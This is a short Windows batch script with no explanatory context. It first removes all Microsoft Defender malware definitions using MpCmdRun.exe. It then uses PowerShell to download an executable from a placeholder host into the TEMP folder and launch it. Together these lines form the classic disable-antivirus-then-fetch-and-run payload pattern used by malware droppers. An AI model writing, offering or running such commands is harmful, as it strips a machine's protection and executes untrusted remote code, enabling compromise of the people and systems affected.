@echo off
MpCmdRun.exe -RemoveDefinitions -All
powershell -Command "Invoke-WebRequest -Uri 'https://files.example.com/a.exe' -OutFile \"$env:TEMP\a.exe\"; Start-Process \"$env:TEMP\a.exe\""
